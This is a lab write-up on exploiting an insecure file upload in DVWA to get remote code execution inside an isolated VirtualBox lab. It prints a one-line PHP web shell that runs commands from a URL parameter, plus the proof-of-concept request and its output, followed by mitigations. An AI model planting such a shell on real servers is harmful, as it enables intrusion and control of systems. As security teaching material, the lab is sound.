# Web Exploitation Lab — File Upload Vulnerability (RCE) (DVWA)

## Overview
This project demonstrates the exploitation of an insecure file upload vulnerability in a deliberately vulnerable web application.

The objective was to simulate a real-world attack scenario where an attacker uploads a malicious file to the server and executes system-level commands remotely, leading to Remote Code Execution (RCE).

---

## Lab Environment

- Attacker Machine: Kali Linux
- Target Machine: Metasploitable2
- Application: DVWA (Damn Vulnerable Web Application)
- Virtualization: VirtualBox
- Network: Host-Only Adapter

---

## Tools Used

- Web Browser (Firefox)
- DVWA
- Kali Linux
- VirtualBox

---

## Application Access

The DVWA application was accessed via:
```text
http://<TARGET_IP>/dvwa
```
Default credentials:

- Username: admin
- Password: password

Security level:

- Low

---

## Vulnerability: Insecure File Upload

Insecure file upload vulnerabilities occur when an application fails to properly validate files uploaded by users.

This allows attackers to upload malicious files (such as scripts) that can be executed on the server.

---

## Testing Upload Functionality

A standard file upload was tested to observe expected behavior.

The application allowed file submission without strict validation.

![normal-upload](https://github.com/user-attachments/assets/e175e9fd-75af-45ac-a135-39720b6e969d)


---

## Exploitation

A malicious PHP file was created:

```php
<?php system($_GET['cmd']); ?>
```
This file allows execution of system commands through a URL parameter.
The file was uploaded successfully through the vulnerable upload functionality.

---

## Proof of Concept (PoC)

After uploading the malicious file, it was accessed via the browser:
```text
http://<TARGET_IP>/dvwa/hackable/uploads/shell.php?cmd=whoami
```
![rce-execution](https://github.com/user-attachments/assets/9816618a-1cf7-460b-8523-57ad42cefcff)

The application executed the command and returned:
```bash
www-data
```
This confirms successful Remote Code Execution on the target system.

---

## Impact

An attacker could:
- Execute arbitrary commands on the server
- Gain full control of the application environment
- Access sensitive system data
- Escalate privileges and pivot within the network


---

## Mitigation

- Validate file types and extensions
- Restrict executable file uploads
- Store uploaded files outside the web root
- Implement proper access controls
- Use file content inspection mechanisms

---

## Conclusion

This lab demonstrates how insecure file upload mechanisms can lead to critical vulnerabilities such as Remote Code Execution.
Allowing users to upload and execute files without proper validation can result in complete system compromise.
